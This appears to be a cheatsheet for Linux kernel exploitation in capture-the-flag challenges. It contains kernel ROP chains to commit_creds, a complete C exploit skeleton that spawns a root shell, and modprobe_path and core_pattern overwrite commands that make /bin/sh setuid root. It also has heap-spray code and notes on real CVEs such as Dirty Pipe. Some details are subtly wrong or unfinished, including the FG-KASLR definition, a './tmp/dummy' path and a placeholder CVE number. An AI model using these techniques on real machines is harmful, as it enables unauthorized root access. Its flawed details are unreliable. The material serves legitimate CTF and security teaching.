# Linux Kernel Exploitation — CTF Pwn Cheatsheet

> Kernel-space pwn: vulnerable kernel modules (LKMs) → root privesc. CTF reality: you're given a kernel + initramfs + a vulnerable module. Boot in QEMU, find the bug, exploit it, read `/root/flag`.
> The classic kernel-pwn flow: stack/heap bug in module → leak kernel base (bypass KASLR) → ROP into `commit_creds(prepare_kernel_cred(0))` → return to userland → spawn shell → read flag.
> **Beginner path**: §0–§4 once. §5 (commit_creds) is the universal exploit pattern. §6 (mitigation bypasses) for hard mode.

---

## 0. Mental model

5 walls in kernel pwn:

1. **Bug wall** — what's the bug in the LKM? (Stack BoF, heap UAF, double-fetch, type confusion.)
2. **KASLR wall** — kernel base randomized. Need a leak.
3. **SMEP/SMAP wall** — kernel can't execute user code (SMEP) or access user memory directly (SMAP).
4. **KPTI wall** — kernel page-table isolation. Direct ret-to-userland may fail.
5. **Exit wall** — once `commit_creds` runs, you must cleanly return to userspace as root.

### Signals it's a kernel-pwn challenge

- Folder contains: `bzImage` (kernel), `initramfs.cpio.gz`, `qemu.sh` startup script, `chal.ko` (the vulnerable module).
- README says "exploit our kernel module".
- Challenge runs a QEMU VM you connect to via SSH or serial.

---

## 1. Setup — extracting + analyzing

### 1.1 Extract initramfs

```bash
mkdir initramfs && cd initramfs
zcat ../initramfs.cpio.gz | cpio -idm
ls                                              # bin/ etc/ root/ chal.ko etc.
```

### 1.2 Find the vulnerable module

```bash
find . -name '*.ko'                             # kernel modules
file chal.ko                                     # ELF; 64-bit relocatable
strings chal.ko | head                          # info
```

### 1.3 Analyze

Open in Ghidra/IDA. Look at:
- `init_module` / `cleanup_module` — entry points.
- `ioctl` handler — most common attack surface.
- `read` / `write` handlers — input/output sinks.
- `copy_from_user` / `copy_to_user` — user→kernel data flow.

### 1.4 Boot QEMU

```bash
qemu-system-x86_64 \
    -m 128M \
    -kernel bzImage \
    -initrd initramfs.cpio.gz \
    -nographic \
    -append "console=ttyS0 nokaslr"            # add nokaslr for local debug
```

`nokaslr` disables KASLR; remove for remote challenge.

### 1.5 GDB-attach QEMU

```bash
# In qemu.sh, add: -s (open gdb stub on port 1234)
gdb ./vmlinux
(gdb) target remote :1234
(gdb) b *0xffff_...             # break at kernel address
```

`vmlinux` is the uncompressed kernel. Extract from `bzImage`:

```bash
extract-vmlinux ./bzImage > vmlinux
# Or:
./extract-vmlinux ./bzImage > vmlinux  # script from kernel source
```

### 1.6 Repackage initramfs (after editing exploit)

```bash
cd initramfs
find . -print0 | cpio --null -ov --format=newc | gzip -9 > ../initramfs.cpio.gz
```

---

## 2. The exploit flow (universal)

```
1. Crash the module → find offset / leak.
2. Leak kernel address → break KASLR.
3. Build ROP chain in kernel:
   - commit_creds(prepare_kernel_cred(0))
   - swapgs / iretq → return to userspace
4. In userspace post-return: spawn shell, read /root/flag.
```

---

## 3. Mitigation glossary

### 3.1 KASLR (Kernel Address Space Layout Randomization)

Kernel base randomized at boot. `commit_creds` etc. are at fixed offsets from kernel base.

Bypass: leak any kernel pointer → compute kernel base.

### 3.2 SMEP (Supervisor Mode Execution Prevention)

CPU prevents kernel from executing pages in user-mode memory. Shellcode in user-space → kernel crash if jumped to.

Bypass: pure ROP in kernel-text, or unset SMEP via CR4 register.

### 3.3 SMAP (Supervisor Mode Access Prevention)

CPU prevents kernel from reading/writing user-mode memory (except via `copy_from_user` / `copy_to_user`).

Bypass: write ROP chain into kernel-mode memory, or use `stac`/`clac` instructions, or unset SMAP via CR4.

### 3.4 KPTI (Kernel Page-Table Isolation)

Post-Meltdown mitigation. Kernel pages not mapped in user PT and vice versa. Direct `ret` from kernel to userland crashes.

Bypass: use `swapgs; iretq` properly, or use the trampoline `swapgs_restore_regs_and_return_to_usermode`.

### 3.5 KASLR + KPTI together = "FG-KASLR"

Function-Granular KASLR — each function shuffled separately. Defeats simple-offset leaks.

### 3.6 Other

- **CFI** — Control Flow Integrity. Indirect calls validated.
- **kfence** — memory-fence allocator.
- **Stack canary** — same as userspace; per-task.

### 3.7 Check mitigations

In kernel config (from /proc/config.gz if available):
```bash
zcat /proc/config.gz | grep -E "RANDOMIZE|SMEP|SMAP|KPTI|FORTIFY|REFCOUNT"
```

---

## 4. Common bug patterns in kernel modules

### 4.1 Stack BoF in ioctl

```c
static long my_ioctl(struct file *f, unsigned int cmd, unsigned long arg) {
    char buf[64];
    if (cmd == 0xdead) {
        copy_from_user(buf, (void*)arg, 0x100);    // 0x100 into 64-byte buffer
    }
}
```

Classic stack BoF — overwrite saved RIP.

### 4.2 Heap (kmalloc) overflow

```c
char *kbuf = kmalloc(size, GFP_KERNEL);
copy_from_user(kbuf, user_buf, len);          // len > size → overflow
```

Same as glibc heap pwn but with kernel slab allocator (SLAB/SLUB).

### 4.3 UAF

```c
struct obj *p = ...;
kfree(p);
p->fn();                                       // dangling pointer call
```

### 4.4 Double-fetch

```c
copy_from_user(&hdr, user, sizeof(hdr));
copy_from_user(buf, user + hdr.offset, hdr.size);
// If user changes hdr between fetches via separate thread → race
```

### 4.5 Refcount underflow

```c
atomic_dec(&obj->refcount);
if (atomic_read(&obj->refcount) == 0) kfree(obj);
```

If multiple dec without inc → premature free → UAF.

### 4.6 Use-after-something-strange

NULL deref + commit_creds in interrupt context (legacy kernel) → privesc via /proc/sys/vm/mmap_min_addr=0.

---

## 5. The commit_creds payload — universal exploit

`commit_creds(prepare_kernel_cred(NULL))` resets current task's creds to root.

### 5.1 The chain

```c
// In your exploit (kernel-space ROP)
prepare_kernel_cred(0)   →  returns struct cred* with uid=0
commit_creds(that_cred)  →  installs as current task's creds
return to userspace
```

### 5.2 Find addresses

```bash
# In QEMU console (or via /proc/kallsyms if accessible):
cat /proc/kallsyms | grep -E "commit_creds|prepare_kernel_cred"
# ffffffff8108a3c0 T commit_creds
# ffffffff8108a720 T prepare_kernel_cred
```

If `/proc/kallsyms` access blocked (you see 0000000000000000), extract from vmlinux:

```bash
nm vmlinux | grep -E "commit_creds|prepare_kernel_cred"
```

These are at fixed offsets from kernel base.

### 5.3 The ROP chain (no KPTI)

```python
# Assume offset known:
KERNEL_BASE = leaked - some_known_offset
commit_creds = KERNEL_BASE + 0x000_a3c0
prepare_kernel_cred = KERNEL_BASE + 0x000_a720
pop_rdi = KERNEL_BASE + 0xN                    # find in vmlinux
ret = ...
swapgs = ...
iretq = ...

chain = b'A' * offset                          # padding
chain += p64(pop_rdi) + p64(0)
chain += p64(prepare_kernel_cred)
chain += p64(pop_rdi) + p64(0)                 # actually we need result in rdi
# Wait: prepare_kernel_cred returns in rax. Need to pop rax → rdi.
chain += p64(mov_rdi_rax_or_xchg)              # gadget that does rdi = rax
chain += p64(commit_creds)
# Now we're root. Return to userspace.
chain += p64(swapgs)                            # restore user GS
chain += p64(iretq)
chain += p64(userland_function)                # rip after iret
chain += p64(user_cs)                           # cs
chain += p64(user_rflags)
chain += p64(user_rsp)
chain += p64(user_ss)
```

### 5.4 With KPTI — use trampoline

The kernel itself has a function `swapgs_restore_regs_and_return_to_usermode`. Jump there with the right stack layout:

```python
trampoline = KERNEL_BASE + offset_of_kpti_trampoline + 22   # skip first push instructions

# Trampoline expects:
#   rsp[0]: registers (rcx, r11, r10, r9, r8, ...)  (depends)
#   ... and ultimately iretq frame ...
# Simplest:
chain += p64(trampoline)
chain += p64(0) * 4                             # padding for register pops
chain += p64(user_rip)
chain += p64(user_cs)
chain += p64(user_rflags)
chain += p64(user_rsp)
chain += p64(user_ss)
```

### 5.5 Save user-state before triggering kernel bug

```c
unsigned long user_cs, user_ss, user_rflags, user_rsp;

void save_state() {
    asm("movq %%cs, %0\n"
        "movq %%ss, %1\n"
        "pushfq\n"
        "popq %2\n"
        "movq %%rsp, %3\n"
        : "=r"(user_cs), "=r"(user_ss),
          "=r"(user_rflags), "=r"(user_rsp));
}

void shell() {
    if (getuid() == 0) {
        system("/bin/sh");
    }
    exit(0);
}
```

### 5.6 The full exploit skeleton (userland)

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/ioctl.h>

unsigned long user_cs, user_ss, user_rflags, user_rsp;
unsigned long kernel_base, commit_creds, prepare_kernel_cred;

void save_state() { /* asm above */ }
void shell() {
    char *args[] = {"/bin/sh", NULL};
    execve("/bin/sh", args, NULL);
}

int main() {
    save_state();

    int fd = open("/dev/chal", O_RDWR);

    // Leak kernel address
    leak_kernel_base(fd);

    // Compute offsets
    commit_creds = kernel_base + 0x000_a3c0;
    prepare_kernel_cred = kernel_base + 0x000_a720;
    // ... gadgets ...

    // Build payload
    unsigned long payload[100];
    int i = 0;
    payload[i++] = 0x4141414141414141;             // ... saved RBP
    payload[i++] = pop_rdi;
    payload[i++] = 0;
    payload[i++] = prepare_kernel_cred;
    payload[i++] = mov_rdi_rax;                     // gadget transferring rax → rdi
    payload[i++] = commit_creds;
    payload[i++] = swapgs_restore_regs_and_return_to_usermode + 22;
    payload[i++] = 0; payload[i++] = 0;             // padding for register pops
    payload[i++] = (unsigned long)shell;
    payload[i++] = user_cs;
    payload[i++] = user_rflags;
    payload[i++] = user_rsp;
    payload[i++] = user_ss;

    // Trigger bug
    ioctl(fd, BUG_CMD, payload);

    return 0;
}
```

Compile:
```bash
gcc -static -o exploit exploit.c
# Copy to initramfs root, repackage, boot QEMU.
```

---

## 6. KASLR bypass strategies

### 6.1 /proc/kallsyms

If accessible (kptr_restrict = 0), it lists all kernel symbols with their addresses. Easy win.

```bash
cat /proc/kallsyms | head
```

If returns all zeros → restricted.

### 6.2 dmesg

If `dmesg` shows kernel addresses (`%p` in printk pre-2018 leaks addresses) — leak via `dmesg` access.

### 6.3 Leak from your bug

A read primitive can leak kernel pointers:
- Read uninitialized kernel stack memory (returns leftover from previous syscall).
- UAF read on a struct with embedded function pointers (gives vtable address).
- Read kernel msg structures, page tables, etc.

### 6.4 Side-channel KASLR leaks

Spectre / Meltdown-style: time access to kernel pages. Recent CVE-2024-XXXX series. Niche.

### 6.5 Specific bugs that leak

- `/proc/timer_list`, `/proc/zoneinfo`, `/proc/iomem` historically leaked kernel pointers.
- `/sys/module/*/sections/.text` if accessible → module base.

---

## 7. SMEP / SMAP bypass

### 7.1 Disable SMEP via CR4

```c
unsigned long cr4 = read_cr4() & ~0x100000;       // clear SMEP bit (bit 20)
write_cr4(cr4);
```

But these are privileged instructions. In ROP:

```python
# Find: mov cr4, rdi; pop rbp; ret
mov_cr4_rdi = KERNEL_BASE + 0xN
pop_rdi = ...
chain = [pop_rdi, 0x6f0, mov_cr4_rdi, ...]       # 0x6f0 = SMEP off bit
```

### 7.2 SMEP/SMAP via valid kernel ROP (skip)

Don't try to execute user shellcode at all — pure ROP in kernel-text. Avoids SMEP entirely.

For SMAP: use `copy_to_user` syscalls, or write ROP chain to kernel-resident memory (kmalloc'd buffer).

### 7.3 STAC instruction

`stac` allows SMAP-protected access. Find a `stac; ret` gadget in kernel.

---

## 8. KPTI bypass

### 8.1 Use the trampoline

KPTI keeps two page-tables. The transition function `swapgs_restore_regs_and_return_to_usermode` does it correctly.

```bash
nm vmlinux | grep swapgs_restore
# ffffffff81c01000 T swapgs_restore_regs_and_return_to_usermode
```

Jump to this address + 22 (or +29, depends on kernel version) — skips the register pops you don't have stack values for.

### 8.2 Set process to "kernel mode" trick

Some kernels have a flag `task->kernel_thread = 1` — usually unwritable, but in some bugs accessible via UAF.

---

## 9. modprobe_path / core_pattern overwrite

When you have arbitrary kernel-memory write (not RIP control), overwrite these strings:

### 9.1 `modprobe_path`

```bash
nm vmlinux | grep modprobe_path
# ffffffff_xxx D modprobe_path
```

Default: `/sbin/modprobe`. Overwrite with `/tmp/x.sh`.

Then trigger modprobe execution as root:

```bash
echo -e "#!/bin/sh\nchmod 4755 /bin/sh" > /tmp/x.sh
chmod +x /tmp/x.sh

# Trigger: any binary execution with unknown magic → calls modprobe
echo -e "\xff\xff\xff\xff" > /tmp/dummy
chmod +x /tmp/dummy
./tmp/dummy                            # kernel tries modprobe → runs /tmp/x.sh as root!
```

After: `/bin/sh` is setuid root → shell as root.

### 9.2 `core_pattern`

Default: `core` or `|/usr/lib/systemd/systemd-coredump`. Overwrite with `|/tmp/x.sh`.

Trigger: cause your process to segfault → kernel pipes core to `/tmp/x.sh` running as root.

```bash
echo -e "|/tmp/x.sh" > /proc/sys/kernel/core_pattern   # if writable; usually root-only
# Or write directly to kernel memory.
```

### 9.3 `poweroff_cmd`

Default: `/sbin/poweroff`. Overwrite. Trigger via `LINUX_REBOOT_CMD_POWER_OFF` or similar.

### 9.4 Why these are gold

No need for KPTI/SMEP/SMAP bypass — you just need ARBITRARY WRITE to a known kernel address. The kernel itself executes your command.

---

## 10. Recent CTF kernel archetypes

| Pattern | Setup | Win |
|---|---|---|
| **Stack BoF in ioctl** | classical | KASLR leak → ROP commit_creds |
| **Heap UAF in module** | dangling kobject | kmalloc-spray fake struct |
| **Refcount underflow** | premature kfree | UAF + heap spray |
| **modprobe_path overwrite** | arbitrary write | trigger unknown-magic exec |
| **core_pattern overwrite** | arbitrary write | segfault → root command |
| **NULL deref + mmap_min_addr=0** | legacy | map page at 0; deref → run user code |
| **userfaultfd race** | precise timing | hold kernel inside copy_from_user |
| **Dirty Pipe (CVE-2022-0847)** | overwrite read-only file | overwrite suid binary or /etc/passwd |
| **Dirty COW (CVE-2016-5195)** | TOCTOU on COW pages | overwrite /etc/passwd / suid |
| **eBPF type confusion** | unprivileged BPF (rare now) | full kernel R/W |
| **net/packet race** | older kernel | LPE |
| **/dev/{xx} ioctl underflow** | size arg signed | huge copy_from_user |
| **PoC challenge featuring published CVE** | typical mid-CTF | adapt existing exploit |

---

## 11. Decision tree

```
1. Extract initramfs; analyze module.
2. Identify bug type (BoF / UAF / etc.)
3. KASLR leak path:
   ├─ /proc/kallsyms readable? → use it
   ├─ dmesg / printk %p? → leak from there
   └─ bug-specific: read uninit'd stack / vtable
4. Build kernel ROP:
   ├─ Pure ROP commit_creds → swapgs → iretq
   ├─ OR: modprobe_path overwrite (if arbitrary write)
   ├─ OR: core_pattern overwrite (same)
5. Trigger.
6. After return → shell → cat /root/flag
```

---

## 12. Tools

| Tool | Use |
|---|---|
| `qemu-system-x86_64` | run the challenge kernel |
| `extract-vmlinux` | uncompress bzImage |
| `cpio` | extract/repack initramfs |
| Ghidra / IDA | RE the .ko |
| `nm vmlinux` | symbol table |
| `cat /proc/kallsyms` | runtime symbols (if accessible) |
| `gef-extras` / pwndbg with kernel support | kernel debugging |
| **pwntools** | userland-side exploit scripting |
| **kernel-pwn / kROP-tools** | gadget finders for kernel binaries |
| `ropper -f vmlinux` | gadgets |
| `kASLR-tools` | various |

---

## 13. Payload library

### 13.1 Trigger ioctl with payload

```c
int fd = open("/dev/chal", O_RDWR);
ioctl(fd, IOCTL_NUM, payload_buf);
```

### 13.2 Heap spray (kmalloc slab)

To get a controlled object adjacent to victim chunk:

```c
// In kernel, kmalloc(256, ...) uses slab kmalloc-256.
// Spray many same-size allocs from user via msgmsg or setxattr.

for (int i = 0; i < 1000; i++) {
    msgsnd(msqid, &msg, 240, 0);              // creates kmalloc-256 object
}
```

Common spray primitives:
- `msgsnd` / `msgrcv`
- `add_key` / `keyctl`
- `setxattr`
- `userfaultfd`
- `sk_buff` (skb_msg)

### 13.3 read /root/flag

```c
execlp("/bin/sh", "sh", NULL);              // shell from root after commit_creds
// Or:
char buf[256];
int fd = open("/root/flag", O_RDONLY);
read(fd, buf, sizeof(buf));
write(1, buf, sizeof(buf));
```

---

## 14. Common gotchas

- **`nokaslr` for local debugging** — remove for remote.
- **`init` script may set `kptr_restrict=2`** → /proc/kallsyms returns 0s. Look for other leaks.
- **`prepare_kernel_cred` returns in rax** — need `mov rdi, rax` gadget to call `commit_creds(rax)`.
- **iretq frame layout (5 entries):** rip, cs, rflags, rsp, ss.
- **KPTI trampoline offset varies** by kernel version — typically `+22` or `+29` past the function start.
- **Compile exploit static** (`-static`) — initramfs may not have libc shared.
- **Use `setuid(0)` after `commit_creds`** to be safe.
- **For modprobe trick**: it runs once. Cache `/bin/sh -p` for re-trigger if needed.
- **For Dirty Pipe**: works only on specific kernel versions with the bug present.
- **`vmlinux` size**: ~50MB; gdb load is slow.
- **For ASLR-protected kernel**: each boot, addresses differ; rerun leak each time.

---

## 15. Sources

- **pwn.college** — Kernel module. **The best free kernel-pwn resource.**
- **midas blog / midas-rmd** — kernel writeups.
- **Linux Kernel Exploitation Course** — many free.
- **CTFtime kernel-pwn tagged writeups** (search "kernel").
- **Dirty Pipe / Dirty COW** writeups.
- **KernelCTF** (kCTF) — Google's kernel-pwn arena.
- **xairy GitHub** — Andrey Konovalov's syzkaller / kernel research.
- **Project Zero blog** — kernel bug deep-dives.
- **Linux Kernel source `kernel/cred.c`** — read `commit_creds`.
- **HackTheBox / TryHackMe kernel rooms**.
- **HITCON / DEF CON kernel CTF writeups**.

---

**Print this. Kernel pwn CTF = "find bug in .ko → leak KASLR → ROP commit_creds → spawn root shell". `modprobe_path` / `core_pattern` overwrites SHORTCUT the entire mitigation dance when you have arbitrary kernel write. pwn.college's kernel module is the single best starting point.**
